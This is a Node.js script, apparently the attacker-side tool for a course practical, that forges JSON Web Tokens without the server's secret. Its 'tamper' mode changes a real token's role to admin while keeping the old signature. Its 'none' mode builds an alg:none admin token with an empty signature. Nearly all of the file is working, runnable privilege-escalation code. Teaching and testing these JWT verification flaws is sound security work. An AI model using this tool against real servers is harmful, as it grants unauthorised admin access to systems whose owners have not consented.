// ============================================================================
//  JWT attack helper (the "attacker" side of Practical 5).
//  Forges tokens WITHOUT knowing the server's signing secret.
//
//    node attack.js tamper <token>   Take a real token, flip its role to
//                                    "admin", keep the old signature untouched.
//                                    (Works when the server never verifies the
//                                    signature.)
//
//    node attack.js none [user]      Forge a token with header alg:"none" and
//                                    role:"admin" and an EMPTY signature.
//                                    (Works when the server honours alg:none.)
//
//  Both attacks require NO secret - that is the whole point.
// ============================================================================

const b64url = (buf) => Buffer.from(buf).toString('base64')
  .replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const b64urlJson = (obj) => b64url(JSON.stringify(obj));
const fromB64url = (s) => Buffer.from(s.replace(/-/g, '+').replace(/_/g, '/'), 'base64');

const [, , cmd, arg] = process.argv;

if (cmd === 'tamper') {
  if (!arg) { console.error('usage: node attack.js tamper <token>'); process.exit(1); }
  const [h, p, sig = ''] = arg.split('.');
  const payload = JSON.parse(fromB64url(p).toString('utf8'));
  payload.role = 'admin';                 // privilege escalation
  // Re-encode the payload; leave the header and the (now invalid) signature as-is.
  console.log(`${h}.${b64urlJson(payload)}.${sig}`);
} else if (cmd === 'none') {
  const header = { alg: 'none', typ: 'JWT' };
  const now = Math.floor(Date.now() / 1000);
  const payload = { sub: arg || 'attacker', role: 'admin', iat: now, exp: now + 3600 };
  // alg:none tokens carry an empty signature segment.
  console.log(`${b64urlJson(header)}.${b64urlJson(payload)}.`);
} else {
  console.error('usage: node attack.js <tamper <token> | none [user]>');
  process.exit(1);
}
